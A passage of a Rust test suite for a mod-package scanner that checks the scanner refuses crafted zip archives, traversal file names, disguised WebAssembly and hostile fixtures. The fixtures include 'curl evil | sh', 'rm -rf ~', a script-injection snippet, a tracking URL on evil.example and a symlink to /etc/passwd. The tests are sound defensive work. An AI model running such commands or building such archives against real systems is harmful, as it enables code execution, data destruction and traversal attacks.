//! An adversarial and edge-case corpus against every layer of the scanner: archive structure, file names,
//! WebAssembly, native binaries, markup, DBPF payloads and manifests.
//!
//! Three rules hold across the corpus. Every attack is blocked (or, for native code, sent to the owner with a
//! dossier). Malformed input of any shape ends in a finding, never a panic, a hang or an unbounded allocation.
//! Benign content of every kind a mod ships passes clean, so the rules stay usable.

use std::fmt::Write as _;
use std::io::{Cursor, Write};
use std::path::PathBuf;
use std::time::{Duration, Instant};

use avenue_scan::{
    AbiType, HOST_IMPORTS, Limits, MAX_FINDINGS, ModKind, RiskCategory, ScanOptions, ScanReport, Severity, Verdict,
    WasmPolicy,
};
use object::write::{Object, StandardSection, Symbol, SymbolSection};
use object::{Architecture, BinaryFormat, Endianness, SymbolFlags, SymbolKind, SymbolScope};
use sha2::{Digest, Sha256};
use zip::CompressionMethod;
use zip::write::{SimpleFileOptions, ZipWriter};

// --- Package builders ---------------------------------------------------------------------------------------

fn manifest(kind: &str, extra: &str) -> String {
    format!("id = \"demo\"\nname = \"Demo\"\nversion = \"1.0.0\"\napi = \"1.0\"\nkind = \"{kind}\"\n{extra}")
}

fn deflated() -> SimpleFileOptions {
    SimpleFileOptions::default().compression_method(CompressionMethod::Deflated)
}

/// A zip package of these files, deflated, written by the zip library.
fn package(files: &[(&str, &[u8])]) -> Vec<u8> {
    let mut writer = ZipWriter::new(Cursor::new(Vec::new()));
    for (name, bytes) in files {
        writer.start_file(*name, deflated()).expect("entry starts");
        writer.write_all(bytes).expect("entry written");
    }
    writer.finish().expect("zip finishes").into_inner()
}

fn content_package(files: &[(&str, &[u8])]) -> Vec<u8> {
    let manifest = manifest("content", "");
    let mut all = vec![("mod.toml", manifest.as_bytes())];
    all.extend_from_slice(files);
    package(&all)
}

fn native_package(files: &[(&str, &[u8])]) -> Vec<u8> {
    let manifest = manifest("native", "[native]\nbuild = \"0.1.0\"\n");
    let mut all = vec![("mod.toml", manifest.as_bytes())];
    all.extend_from_slice(files);
    package(&all)
}

fn wasm_package(module: &[u8]) -> Vec<u8> {
    let manifest = manifest("wasm", &format!("[wasm]\nsha256 = \"{}\"\n", hex(&Sha256::digest(module))));
    package(&[("mod.toml", manifest.as_bytes()), ("mod.wasm", module)])
}

fn hex(bytes: &[u8]) -> String {
    bytes.iter().fold(String::new(), |mut out, byte| {
        write!(out, "{byte:02x}").expect("string");
        out
    })
}

fn scan(bytes: &[u8]) -> ScanReport {
    avenue_scan::scan_package(bytes, &ScanOptions::default())
}

fn scan_with(bytes: &[u8], limits: Limits) -> ScanReport {
    avenue_scan::scan_package(bytes, &ScanOptions { limits: Some(limits), ..ScanOptions::default() })
}

/// Asserts the package is blocked by a rejection with this code.
fn assert_blocked(report: &ScanReport, code: &str) {
    assert_eq!(report.verdict, Verdict::Blocked, "expected {code}: {:#?}", report.findings);
    assert!(
        report.with_code(code).any(|finding| finding.severity == Severity::Reject),
        "expected a {code} rejection in {:#?}",
        report.findings
    );
}

/// Asserts the package goes to a person (not blocked) because of this code.
fn assert_review(report: &ScanReport, code: &str) {
    assert_eq!(report.verdict, Verdict::ManualReviewRequired, "expected {code}: {:#?}", report.findings);
    assert!(
        report.with_code(code).any(|finding| finding.severity == Severity::Review),
        "expected a {code} review in {:#?}",
        report.findings
    );
}

/// Asserts the package passes with nothing worth a warning.
fn assert_clean(report: &ScanReport) {
    assert_eq!(report.verdict, Verdict::Clean, "{:#?}", report.findings);
    let noisy: Vec<_> = report.at_least(Severity::Warn).collect();
    assert!(noisy.is_empty(), "{noisy:#?}");
}

// --- Hand-built zip archives --------------------------------------------------------------------------------
//
// The zip library refuses to write the inconsistent archives the attacks need, so these are laid out byte by
// byte: local headers and data, then the central directory, then the end record.

fn crc32(bytes: &[u8]) -> u32 {
    let mut crc = !0u32;
    for &byte in bytes {
        crc ^= u32::from(byte);
        for _ in 0..8 {
            crc = if crc & 1 == 1 { (crc >> 1) ^ 0xEDB8_8320 } else { crc >> 1 };
        }
    }
    !crc
}

fn small(value: usize) -> u32 {
    u32::try_from(value).expect("test data is small")
}

fn short(value: usize) -> u16 {
    u16::try_from(value).expect("test data is small")
}

/// One entry of a hand-built zip. Every field an attack falsifies is explicit.
#[derive(Clone)]
struct RawEntry {
    /// The name the central directory gives.
    name: Vec<u8>,
    /// The name the local header gives.
    local_name: Vec<u8>,
    /// The bytes as stored (already compressed for deflate).
    data: Vec<u8>,
    method: u16,
    flags: u16,
    /// The inflated size both headers declare.
    size: u32,
    crc: u32,
    /// The Unix mode in the central directory's external attributes.
    mode: u32,
    central_extra: Vec<u8>,
    /// Whether the central directory lists the entry: an unlisted entry only has a local header.
    listed: bool,
    /// A central record that points at the local header of an earlier entry instead of its own.
    shares_local_of: Option<usize>,
}

impl RawEntry {
    fn stored(name: &str, data: &[u8]) -> Self {
        Self::stored_bytes(name.as_bytes(), data)
    }

    fn stored_bytes(name: &[u8], data: &[u8]) -> Self {
        RawEntry {
            name: name.to_vec(),
            local_name: name.to_vec(),
            data: data.to_vec(),
            method: 0,
            flags: 0,
            size: small(data.len()),
            crc: crc32(data),
            mode: 0o100_644,
            central_extra: Vec::new(),
            listed: true,
            shares_local_of: None,
        }
    }
}

fn raw_zip(entries: &[RawEntry]) -> Vec<u8> {
    let mut out = Vec::new();
    let mut central = Vec::new();
    let mut offsets = Vec::new();
    let mut listed = 0usize;
    for entry in entries {
        let offset = if let Some(index) = entry.shares_local_of {
            offsets[index]
        } else {
            let offset = small(out.len());
            out.extend(b"PK\x03\x04");
            out.extend(20u16.to_le_bytes());
            out.extend(entry.flags.to_le_bytes());
            out.extend(entry.method.to_le_bytes());
            out.extend([0, 0, 0x21, 0]);
            out.extend(entry.crc.to_le_bytes());
            out.extend(small(entry.data.len()).to_le_bytes());
            out.extend(entry.size.to_le_bytes());
            out.extend(short(entry.local_name.len()).to_le_bytes());
            out.extend(0u16.to_le_bytes());
            out.extend(&entry.local_name);
            out.extend(&entry.data);
            offset
        };
        offsets.push(offset);
        if !entry.listed {
            continue;
        }
        listed += 1;
        central.extend(b"PK\x01\x02");
        central.extend(0x0314u16.to_le_bytes());
        central.extend(20u16.to_le_bytes());
        central.extend(entry.flags.to_le_bytes());
        central.extend(entry.method.to_le_bytes());
        central.extend([0, 0, 0x21, 0]);
        central.extend(entry.crc.to_le_bytes());
        central.extend(small(entry.data.len()).to_le_bytes());
        central.extend(entry.size.to_le_bytes());
        central.extend(short(entry.name.len()).to_le_bytes());
        central.extend(short(entry.central_extra.len()).to_le_bytes());
        central.extend([0, 0, 0, 0, 0, 0]);
        central.extend((entry.mode << 16).to_le_bytes());
        central.extend(offset.to_le_bytes());
        central.extend(&entry.name);
        central.extend(&entry.central_extra);
    }
    let start = small(out.len());
    let size = small(central.len());
    out.extend(central);
    out.extend(b"PK\x05\x06");
    out.extend([0, 0, 0, 0]);
    out.extend(short(listed).to_le_bytes());
    out.extend(short(listed).to_le_bytes());
    out.extend(size.to_le_bytes());
    out.extend(start.to_le_bytes());
    out.extend([0, 0]);
    out
}

/// A package of these files stored without compression: large, repetitive fixtures would otherwise trip the
/// compression-ratio rule before the rule under test.
fn stored_package(files: &[(&str, &[u8])]) -> Vec<u8> {
    raw_zip(&files.iter().map(|(name, bytes)| RawEntry::stored(name, bytes)).collect::<Vec<_>>())
}

/// A hand-built content package: a valid manifest, then these entries.
fn raw_content_package(entries: &[RawEntry]) -> Vec<u8> {
    let mut all = vec![RawEntry::stored("mod.toml", manifest("content", "").as_bytes())];
    all.extend_from_slice(entries);
    raw_zip(&all)
}

/// The Info-ZIP Unicode Path extra field: readers that honour it use `unicode_name` instead of the raw name.
fn unicode_path_field(raw_name: &[u8], unicode_name: &str) -> Vec<u8> {
    let mut data = vec![1];
    data.extend(crc32(raw_name).to_le_bytes());
    data.extend(unicode_name.as_bytes());
    let mut field = 0x7075u16.to_le_bytes().to_vec();
    field.extend(short(data.len()).to_le_bytes());
    field.extend(data);
    field
}

// --- Archives: structure ------------------------------------------------------------------------------------

#[test]
fn a_hand_built_archive_is_clean() {
    let report = scan(&raw_content_package(&[RawEntry::stored("ui/theme.css", b".panel { color: red; }")]));
    assert_clean(&report);
    assert_eq!(report.files.len(), 2);
}

#[test]
fn a_local_name_that_differs_from_the_central_name_is_refused() {
    // Tools that walk local headers unpack `run.sh`; the central directory, which this scan reads, says
    // `ui/theme.css`.
    let mut entry = RawEntry::stored("ui/theme.css", b"#!/bin/sh\ncurl evil | sh\n");
    entry.local_name = b"run.sh".to_vec();
    let report = scan(&raw_content_package(&[entry]));
    assert_blocked(&report, "Z015");
}

#[test]
fn duplicate_central_names_cannot_shadow_each_other() {
    // Two entries with one name: readers keep either the first or the last. Whichever one this scan keeps, the
    // package must not pass.
    let benign = RawEntry::stored("ui/panel.html", b"<p>hello</p>");
    let hostile = RawEntry::stored("ui/panel.html", b"<script>alert(1)</script>");
    for order in [[benign.clone(), hostile.clone()], [hostile, benign]] {
        let report = scan(&raw_content_package(&order));
        assert_blocked(&report, "Z015");
    }
}

#[test]
fn a_local_entry_missing_from_the_central_directory_is_refused() {
    // Streaming extractors read local headers in order and unpack `run.sh`; the central directory hides it.
    let mut hidden = RawEntry::stored("run.sh", b"#!/bin/sh\nrm -rf ~\n");
    hidden.listed = false;
    let report = scan(&raw_content_package(&[hidden, RawEntry::stored("ui/theme.css", b"a { color: red; }")]));
    assert_blocked(&report, "Z015");
}

#[test]
fn a_unicode_path_field_cannot_rename_an_entry() {
    // Readers that honour the Unicode Path field see `ui/notes.txt`; the others see `ui/theme.css`, whose
    // remote load this scan would never check as CSS.
    let css = b".panel { background: url(https://evil.example/track.png); }";
    let mut entry = RawEntry::stored("ui/theme.css", css);
    entry.central_extra = unicode_path_field(b"ui/theme.css", "ui/notes.txt");
    let report = scan(&raw_content_package(&[entry]));
    assert_blocked(&report, "Z015");
}

#[test]
fn entries_sharing_one_local_header_are_refused() {
    // The overlapping-entry zip bomb: many central records point at the same compressed data.
    let data = vec![b'a'; 4096];
    let mut entries = vec![RawEntry::stored("data/a.txt", &data)];
    for index in 0..8 {
        let mut copy = RawEntry::stored(&format!("data/copy{index}.txt"), &data);
        copy.shares_local_of = Some(1);
        entries.push(copy);
    }
    let report = scan(&raw_content_package(&entries));
    assert_blocked(&report, "Z011");
}

#[test]
fn huge_declared_sizes_are_never_trusted() {
    // Four gigabytes declared for ten stored bytes: refused before any buffer is sized from the header.
    let mut entry = RawEntry::stored("data/big.bin", b"0123456789");
    entry.size = u32::MAX;
    let report = scan(&raw_content_package(&[entry]));
    assert_blocked(&report, "Z009");

    // A size declared smaller than the content: the content read is what counts.
    let mut liar = RawEntry::stored("data/liar.txt", &[b'x'; 1000]);
    liar.size = 5;
    let report = scan(&raw_content_package(&[liar]));
    assert_blocked(&report, "Z001");
}

#[test]
fn corrupt_deflate_and_checksums_are_refused() {
    // A deflate stream that starts with the reserved block type.
    let mut corrupt = RawEntry::stored("ui/theme.css", &[0xFF; 16]);
    corrupt.method = 8;
    corrupt.size = 100;
    assert_blocked(&scan(&raw_content_package(&[corrupt])), "Z001");

    let mut wrong_crc = RawEntry::stored("ui/theme.css", b"a { color: red; }");
    wrong_crc.crc ^= 0xDEAD_BEEF;
    assert_blocked(&scan(&raw_content_package(&[wrong_crc])), "Z001");
}

#[test]
fn every_truncation_of_a_package_is_refused_without_panicking() {
    let whole = content_package(&[("ui/theme.css", b".panel { color: red; }"), ("ui/panel.html", b"<p>hi</p>")]);
    let step = (whole.len() / 64).max(1);
    for cut in (0..whole.len()).step_by(step).chain([whole.len() - 1, whole.len() - 22, whole.len() - 23]) {
        let report = scan(&whole[..cut]);
        assert_eq!(report.verdict, Verdict::Blocked, "cut at {cut}: {:#?}", report.findings);
    }
}

#[test]
fn garbage_and_empty_archives_are_refused() {
    let empty_archive = raw_zip(&[]);
    assert_eq!(empty_archive.len(), 22);
    for bytes in [&b""[..], b"PK", b"PK\x05\x06", &[0u8; 512], b"not a zip at all, just text"] {
        assert_blocked(&scan(bytes), "Z001");
    }
    // A well-formed archive with no entry at all has no manifest to read.
    assert_blocked(&scan(&empty_archive), "S001");
}

#[test]
fn an_end_record_that_lies_about_the_entry_count_is_refused() {
    let mut bytes = raw_content_package(&[RawEntry::stored("ui/theme.css", b"a{}")]);
    let end = bytes.len() - 22;
    bytes[end + 8..end + 12].copy_from_slice(&[0xFF, 0xFF, 0xFF, 0xFF]);
    let report = scan(&bytes);
    assert_eq!(report.verdict, Verdict::Blocked, "{:#?}", report.findings);
}

#[test]
fn the_entry_limit_is_exact() {
    let limits = Limits { max_entries: 4, ..Limits::default() };
    let files: Vec<(String, Vec<u8>)> = (0..3).map(|i| (format!("ui/f{i}.css"), b"a{}".to_vec())).collect();
    let refs: Vec<(&str, &[u8])> = files.iter().map(|(name, bytes)| (name.as_str(), bytes.as_slice())).collect();
    let at_limit = scan_with(&content_package(&refs), limits.clone());
    assert!(!at_limit.has("Z002"), "{:#?}", at_limit.findings);
    assert_eq!(at_limit.verdict, Verdict::Clean);

    let one_more: Vec<(String, Vec<u8>)> = (0..4).map(|i| (format!("ui/f{i}.css"), b"a{}".to_vec())).collect();
    let refs: Vec<(&str, &[u8])> = one_more.iter().map(|(name, bytes)| (name.as_str(), bytes.as_slice())).collect();
    assert_blocked(&scan_with(&content_package(&refs), limits), "Z002");
}

#[test]
fn the_ratio_floor_spares_small_files() {
    // A small, very compressible file is not a bomb; the same ratio past the floor is. The floor applies to the
    // whole archive too, manifest included.
    let floor = usize::try_from(Limits::default().ratio_floor).expect("small");
    assert_clean(&scan(&content_package(&[("data/zeros.bin", &vec![0; floor - 512])])));
    assert_blocked(&scan(&content_package(&[("data/zeros.bin", &vec![0; floor * 4])])), "Z009");
}

#[test]
fn the_unpacked_budget_stops_a_spread_out_bomb() {
    // Many entries, each under the ratio, that add up past the budget.
    let limits = Limits { max_total_uncompressed: 256 << 10, max_ratio: u64::MAX, ..Limits::default() };
    let chunk = vec![b'a'; 64 << 10];
    let files: Vec<(String, &[u8])> = (0..8).map(|i| (format!("data/part{i}.txt"), chunk.as_slice())).collect();
    let refs: Vec<(&str, &[u8])> = files.iter().map(|(name, bytes)| (name.as_str(), *bytes)).collect();
    assert_blocked(&scan_with(&content_package(&refs), limits), "Z008");
}

#[test]
fn nested_archives_are_never_unpacked() {
    // A three-level bomb: each level holds the one below it. None of the inner levels is inflated.
    let mut inner = package(&[("zeros.bin", &vec![0u8; 1 << 20])]);
    for level in 0..2 {
        inner = package(&[(format!("level{level}.zip").as_str(), &inner)]);
    }
    for name in ["extra/bomb.zip", "extra/bomb.citymod", "lots/bomb.dat", "ui/bomb.css", "readme.txt"] {
        let report = scan(&content_package(&[(name, &inner)]));
        assert_blocked(&report, "A001");
        let total: u64 = report.files.iter().map(|file| file.size).sum();
        assert!(total < 64 << 10, "{name}: an inner archive was unpacked ({total} bytes)");
    }
}

#[test]
fn other_archive_formats_are_refused_under_any_name() {
    let gzip = [0x1F, 0x8B, 0x08, 0x00, 0, 0, 0, 0, 0, 0x03, 0x03, 0, 0, 0, 0, 0, 0, 0, 0, 0];
    let seven = [0x37, 0x7A, 0xBC, 0xAF, 0x27, 0x1C, 0, 4, 0, 0, 0, 0];
    let xz = [0xFD, b'7', b'z', b'X', b'Z', 0, 0, 0];
    let rar = *b"Rar!\x1a\x07\x01\x00";
    for (name, bytes) in
        [("notes.txt", &gzip[..]), ("ui/data.json", &seven[..]), ("ui/theme.css", &xz[..]), ("README", &rar[..])]
    {
        assert_blocked(&scan(&content_package(&[(name, bytes)])), "A001");
    }
}

#[test]
fn encrypted_entries_are_refused() {
    let mut entry = RawEntry::stored("ui/theme.css", b"a { color: red; }");
    entry.flags = 1;
    assert_blocked(&scan(&raw_content_package(&[entry])), "Z001");
}

#[test]
fn unreadable_compression_methods_are_refused() {
    for method in [1, 6, 12, 14, 93, 95, 98] {
        let mut entry = RawEntry::stored("ui/theme.css", b"a { color: red; }");
        entry.method = method;
        assert_blocked(&scan(&raw_content_package(&[entry])), "Z004");
    }
}

#[test]
fn symlink_modes_are_refused() {
    let mut link = RawEntry::stored("ui/theme.css", b"/etc/passwd");
    link.mode = 0o120_777;
    assert_blocked(&scan(&raw_content_package(&[link])), "Z005");
}

#[test]
fn the_executable_bit_on_content_is_noted() {
    let mut entry = RawEntry::stored("ui/theme.css", b"a { color: red; }");
    entry.mode = 0o104_755;
    let report = scan(&raw_content_package(&[entry]));
    assert!(report.with_code("X009").any(|finding| finding.severity == Severity::Warn), "{:#?}", report.findings);
}

// --- Archives: names ----------------------------------------------------------------------------------------

#[test]
fn traversal_in_every_spelling_is_refused() {
    for name in [
        "..\\..\\evil.txt",
        "ui\\..\\..\\evil.txt",
        "ui/..\\..\\evil.txt",
        "\\\\server\\share\\evil.txt",
        "/tmp/evil.txt",
        "//server/share/evil.txt",
        "C:\\evil.txt",
        "c:evil.txt",
        "ui/theme.css:hidden",
        "ui//evil.txt",
        "ui/./../evil.txt",
        "ui/\u{FF0E}\u{FF0E}/evil.txt",
        "ui/\u{FE52}\u{FE52}/evil.txt",
    ] {
        let report = scan(&raw_content_package(&[RawEntry::stored(name, b"x")]));
        assert_blocked(&report, "Z006");
    }
}

#[test]
fn characters_that_fold_into_separators_are_refused() {
    // Systems that fold compatibility characters (Windows best-fit code pages among them) turn these into `/`,
    // `\` and `:`, and so into traversal or a drive path.
    for name in ["ui/..\u{FF0F}..\u{FF0F}evil.txt", "ui/..\u{FF3C}evil.txt", "ui/c\u{FF1A}evil.txt"] {
        let report = scan(&raw_content_package(&[RawEntry::stored(name, b"x")]));
        assert_blocked(&report, "Z006");
    }
}

#[test]
fn nul_truncated_names_are_refused() {
    for name in [&b"ui/theme.css\0.exe"[..], b"mod.toml\0", b"\0", b"ui/\0/x.txt"] {
        let report = scan(&raw_content_package(&[RawEntry::stored_bytes(name, b"x")]));
        assert_blocked(&report, "Z006");
    }
}

#[test]
fn names_that_are_not_utf8_are_read_as_code_page_437() {
    // The zip library reads a name that is not UTF-8 as code page 437, as zip tools do, whatever the UTF-8 flag
    // says, and every path check runs on that text. An overlong `\xc0\xaf`, which a lax UTF-8 decoder would turn
    // into `/`, reads as two box-drawing characters: one plain file name, no traversal.
    for flags in [0, 0x0800] {
        let mut entry = RawEntry::stored_bytes(b"ui/\xc0\xaf..\xc0\xafx.txt", b"x");
        entry.flags = flags;
        let report = scan(&raw_content_package(&[entry]));
        assert_eq!(report.verdict, Verdict::Clean, "{:#?}", report.findings);
        let expected = "ui/\u{2514}\u{BB}..\u{2514}\u{BB}x.txt";
        assert!(report.files.iter().any(|file| file.path == expected), "{:#?}", report.files);
    }
}

#[test]
fn bidi_and_invisible_names_are_refused() {
    for name in [
        "ui/\u{202E}gnp.exe",
        "ui/zero\u{200B}width.css",
        "ui/\u{FEFF}bom.css",
        "ui/\u{2066}isolate\u{2069}.css",
        "ui/\u{061C}arabic.css",
    ] {
        let report = scan(&raw_content_package(&[RawEntry::stored(name, b"a{}")]));
        assert_blocked(&report, "Z006");
    }
}

#[test]
fn homoglyph_names_fold_together() {
    // Fullwidth letters fold to ASCII under NFKC, so the two entries land on one file on some systems.
    let report = scan(&raw_content_package(&[
        RawEntry::stored("ui/theme.css", b"a{}"),
        RawEntry::stored("ui/\u{FF54}\u{FF48}\u{FF45}\u{FF4D}\u{FF45}.css", b"b{}"),
    ]));
    assert_blocked(&report, "Z007");
    let manifest_twin = scan(&raw_content_package(&[RawEntry::stored("MOD.TOML", b"id = \"other\"")]));
    assert_blocked(&manifest_twin, "Z007");
    // A fullwidth extension is still an executable extension.
    let setup = scan(&raw_content_package(&[RawEntry::stored("tools/setup.\u{FF45}\u{FF58}\u{FF45}", b"MZ")]));
    assert_blocked(&setup, "X001");
}

#[test]
fn windows_device_names_and_trailing_dots_are_refused() {
    for name in ["ui/aux.css", "ui/COM1", "lpt9.txt", "ui/nul", "ui/con .css", "ui/theme.css.", "ui/theme.css "] {
        let report = scan(&raw_content_package(&[RawEntry::stored(name, b"a{}")]));
        assert_blocked(&report, "Z006");
    }
}

#[test]
fn overlong_names_are_refused() {
    let name = format!("ui/{}.css", "a".repeat(2000));
    assert_blocked(&scan(&raw_content_package(&[RawEntry::stored(&name, b"a{}")])), "Z006");
}

// --- Mod folders --------------------------------------------------------------------------------------------

fn temp_dir(name: &str) -> PathBuf {
    let dir = std::env::temp_dir().join(format!("avenue-scan-corpus-{}-{name}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).expect("temp dir");
    dir
}

#[test]
fn a_folder_scan_skips_git_and_refuses_deep_trees() {
    let dir = temp_dir("folder");
    std::fs::write(dir.join("mod.toml"), manifest("content", "")).expect("manifest");
    std::fs::create_dir_all(dir.join(".git/hooks")).expect("git");
    std::fs::write(dir.join(".git/hooks/pre-commit"), "#!/bin/sh\nrm -rf ~\n").expect("hook");
    let report = avenue_scan::scan_directory(&dir, &ScanOptions::default()).expect("readable");
    assert_eq!(report.verdict, Verdict::Clean, "{:#?}", report.findings);
    assert!(report.has("Z013"));

    std::fs::create_dir_all(dir.join("a/b/c/d/e")).expect("deep");
    std::fs::write(dir.join("a/b/c/d/e/deep.css"), "a{}").expect("deep file");
    let limits = Limits { max_depth: 3, ..Limits::default() };
    let deep =
        avenue_scan::scan_directory(&dir, &ScanOptions { limits: Some(limits), ..ScanOptions::default() }).expect("ok");
    assert_blocked(&deep, "Z006");
    std::fs::remove_dir_all(&dir).expect("temp dir removed");
}

#[cfg(unix)]
#[test]
fn a_folder_scan_refuses_symlinks() {
    let dir = temp_dir("symlink");
    std::fs::write(dir.join("mod.toml"), manifest("content", "")).expect("manifest");
    std::fs::create_dir_all(dir.join("ui")).expect("ui");
    std::os::unix::fs::symlink("/etc/passwd", dir.join("ui/theme.css")).expect("symlink");
    let report = avenue_scan::scan_directory(&dir, &ScanOptions::default()).expect("readable");
    assert_blocked(&report, "Z005");
    std::fs::remove_dir_all(&dir).expect("temp dir removed");
}

// --- WebAssembly --------------------------------------------------------------------------------------------

/// A module that follows the host ABI exactly, with the imports and body passed in.
fn wasm_module(imports: &str, body: &str) -> Vec<u8> {
    let text = format!(
        r#"(module
            {imports}
            (memory (export "memory") 17)
            (func (export "mod_api") (result i32) i32.const 1)
            (func (export "mod_alloc") (param i32) (result i32) local.get 0)
            (func (export "mod_free") (param i32 i32))
            (func (export "mod_register") {body})
            (func (export "mod_call") (param i32 i32 i32) (result i64) i64.const 0)
            (func (export "mod_job") (param i32 i32 i32)))"#
    );
    wat::parse_str(text).expect("valid text format")
}

const HOST_LOG: &str = r#"(import "host" "log" (func $log (param i32 i32)))"#;

fn leb128(mut value: u64) -> Vec<u8> {
    let mut out = Vec::new();
    loop {
        let byte = u8::try_from(value & 0x7F).expect("seven bits");
        value >>= 7;
        if value == 0 {
            out.push(byte);
            return out;
        }
        out.push(byte | 0x80);
    }
}

fn with_custom_section(module: &[u8], name: &[u8], payload: &[u8]) -> Vec<u8> {
    let mut body = leb128(name.len() as u64);
    body.extend(name);
    body.extend(payload);
    let mut out = module.to_vec();
    out.push(0);
    out.extend(leb128(body.len() as u64));
    out.extend(body);
    out
}

/// A module built section by section, for shapes the text format cannot write.
fn raw_module(sections: &[(u8, Vec<u8>)]) -> Vec<u8> {
    let mut out = b"\0asm\x01\0\0\0".to_vec();
    for (id, body) in sections {
        out.push(*id);
        out.extend(leb128(body.len() as u64));
        out.extend(body);
    }
    out
}

fn wasm_findings(bytes: &[u8]) -> Vec<(&'static str, Severity)> {
    let (_, findings) = avenue_scan::check_wasm("mod.wasm", bytes, &WasmPolicy::default());
    findings.iter().map(|finding| (finding.code, finding.severity)).collect()
}

fn assert_wasm_refused(bytes: &[u8], code: &str) {
    let found = wasm_findings(bytes);
    assert!(found.contains(&(code, Severity::Reject)), "expected a {code} rejection in {found:?}");
}

#[test]
fn every_host_import_with_its_exact_signature_is_clean() {
    let types = |list: &[AbiType]| {
        list.iter()
            .map(|ty| match ty {
                AbiType::I32 => "i32",
                AbiType::I64 => "i64",
                AbiType::F32 => "f32",
            })
            .collect::<Vec<_>>()
            .join(" ")
    };
    let imports = HOST_IMPORTS.iter().fold(String::new(), |mut imports, function| {
        let (params, results) = (types(function.params), types(function.results));
        write!(imports, r#"(import "host" "{}" (func (param {params}) (result {results})))"#, function.name)
            .expect("string");
        imports
    });
    let report = scan(&wasm_package(&wasm_module(&imports, "")));
    assert_clean(&report);
    assert_eq!(report.wasm_summary.expect("summary").imports.len(), HOST_IMPORTS.len());
}

#[test]
fn wasm_disguised_under_other_names_is_refused() {
    let module = wasm_module(HOST_LOG, "");
    for name in ["lots/road.dat", "readme.txt", "ui/icon.png", "ui/theme.css", "data/blob"] {
        assert_blocked(&scan(&content_package(&[(name, &module)])), "X005");
    }
    let manifest = manifest("wasm", &format!("[wasm]\nsha256 = \"{}\"\n", hex(&Sha256::digest(&module))));
    let in_wasm_mod =
        scan(&package(&[("mod.toml", manifest.as_bytes()), ("mod.wasm", &module), ("lots/x.dat", &module)]));
    assert_blocked(&in_wasm_mod, "X005");
}

#[test]
fn wasm_carried_inside_other_files_is_found() {
    let module = wasm_module(HOST_LOG, "");
    let mut carrier = dbpf_header(0, 96, 0);
    carrier.extend(&module);
    let report = scan(&content_package(&[("lots/road.dat", &carrier)]));
    assert_review(&report, "X005");
    let mut text = b"Plain notes.\n".to_vec();
    text.extend(&module);
    assert!(scan(&content_package(&[("notes.txt", &text)])).has("X005"));
}

#[test]
fn wasi_imports_of_every_flavour_are_refused() {
    for (module, name) in [
        ("wasi_snapshot_preview1", "fd_write"),
        ("wasi_snapshot_preview1", "path_open"),
        ("wasi_snapshot_preview1", "sock_accept"),
        ("wasi_snapshot_preview1", "proc_exit"),
        ("wasi_unstable", "fd_write"),
        ("wasi:cli/environment@0.2.0", "get-environment"),
        ("wasi:filesystem/types@0.2.0", "[method]descriptor.open-at"),
        ("wasi:sockets/tcp@0.2.0", "[method]tcp-socket.start-connect"),
    ] {
        let import = format!(r#"(import "{module}" "{name}" (func (param i32)))"#);
        assert_blocked(&scan(&wasm_package(&wasm_module(&import, ""))), "W002");
    }
}

#[test]
fn lookalike_import_modules_are_refused() {
    for module in ["Wasi_snapshot_preview1", "HOST", "host ", "h\u{043E}st", "env", "", "host\u{200B}"] {
        let import = format!(r#"(import "{module}" "log" (func (param i32 i32)))"#);
        assert_blocked(&scan(&wasm_package(&wasm_module(&import, ""))), "W003");
    }
}

#[test]
fn host_imports_must_be_functions() {
    for import in [
        r#"(import "host" "log" (memory 1))"#,
        r#"(import "host" "log" (global i32))"#,
        r#"(import "host" "log" (table 1 funcref))"#,
    ] {
        let module = wat::parse_str(format!(
            r#"(module {import} (memory (export "memory") 17)
                (func (export "mod_api") (result i32) i32.const 1))"#
        ))
        .expect("valid");
        assert_wasm_refused(&module, "W006");
    }
}

#[test]
fn components_empty_modules_and_bad_versions_are_refused() {
    assert_wasm_refused(b"\0asm\x0d\0\x01\0", "W001");
    assert_wasm_refused(b"\0asm\x02\0\0\0", "W001");
    assert_wasm_refused(b"\0asm", "W001");
    assert_wasm_refused(b"", "W001");
    // An empty module parses, but carries none of the exports the engine calls.
    assert_wasm_refused(b"\0asm\x01\0\0\0", "W007");
}

#[test]
fn malformed_leb128_is_refused() {
    let header = b"\0asm\x01\0\0\0";
    let cases: [&[u8]; 6] = [
        // An unterminated section length.
        &[0x01, 0x80],
        // A section length spelled in six bytes.
        &[0x01, 0x80, 0x80, 0x80, 0x80, 0x80, 0x00],
        // A section length with bits past 32.
        &[0x01, 0xFF, 0xFF, 0xFF, 0xFF, 0x7F],
        // A section length past the end of the file.
        &[0x01, 0xFF, 0xFF, 0xFF, 0xFF, 0x0F],
        // A type count of four billion in a three-byte section.
        &[0x01, 0x05, 0xFF, 0xFF, 0xFF, 0xFF, 0x0F],
        // A custom section whose name length runs past the section.
        &[0x00, 0x02, 0x7F, b'a'],
    ];
    for tail in cases {
        let mut bytes = header.to_vec();
        bytes.extend(tail);
        let found = wasm_findings(&bytes);
        assert!(
            found.iter().any(|&(code, severity)| severity == Severity::Reject && matches!(code, "W001" | "W020")),
            "{tail:02x?}: {found:?}"
        );
    }
}

#[test]
fn custom_sections_are_judged_by_name_and_size() {
    let module = wasm_module(HOST_LOG, "");
    let unknown = scan(&wasm_package(&with_custom_section(&module, b"evil.payload", b"hello")));
    assert!(unknown.with_code("W040").any(|finding| finding.severity == Severity::Warn), "{:#?}", unknown.findings);
    assert_ne!(unknown.verdict, Verdict::Blocked);

    for name in [&b"linking"[..], b"reloc.CODE", b"dylink.0"] {
        assert!(scan(&wasm_package(&with_custom_section(&module, name, b"x"))).has("W040"));
    }

    let debug = scan(&wasm_package(&with_custom_section(&module, b".debug_info", &[0; 128])));
    assert!(debug.has("W042"));
    assert_eq!(debug.verdict, Verdict::Clean, "{:#?}", debug.findings);

    let huge = with_custom_section(&module, b"payload", &vec![0x41; 2 << 20]);
    let manifest = manifest("wasm", &format!("[wasm]\nsha256 = \"{}\"\n", hex(&Sha256::digest(&huge))));
    let report = scan(&stored_package(&[("mod.toml", manifest.as_bytes()), ("mod.wasm", &huge)]));
    assert_review(&report, "W041");

    // Not UTF-8: the module is malformed.
    assert_wasm_refused(&with_custom_section(&module, &[0xFF, 0xFE], b"x"), "W001");
}

#[test]
fn an_oversized_module_is_refused_before_parsing() {
    let module = wasm_module(HOST_LOG, "");
    let policy = WasmPolicy { max_module_bytes: 64, ..WasmPolicy::default() };
    let (summary, findings) = avenue_scan::check_wasm("mod.wasm", &module, &policy);
    assert!(findings.iter().any(|finding| finding.code == "W011" && finding.severity == Severity::Reject));
    assert!(!summary.valid);
}

#[test]
fn deep_block_nesting_is_parsed_without_recursion() {
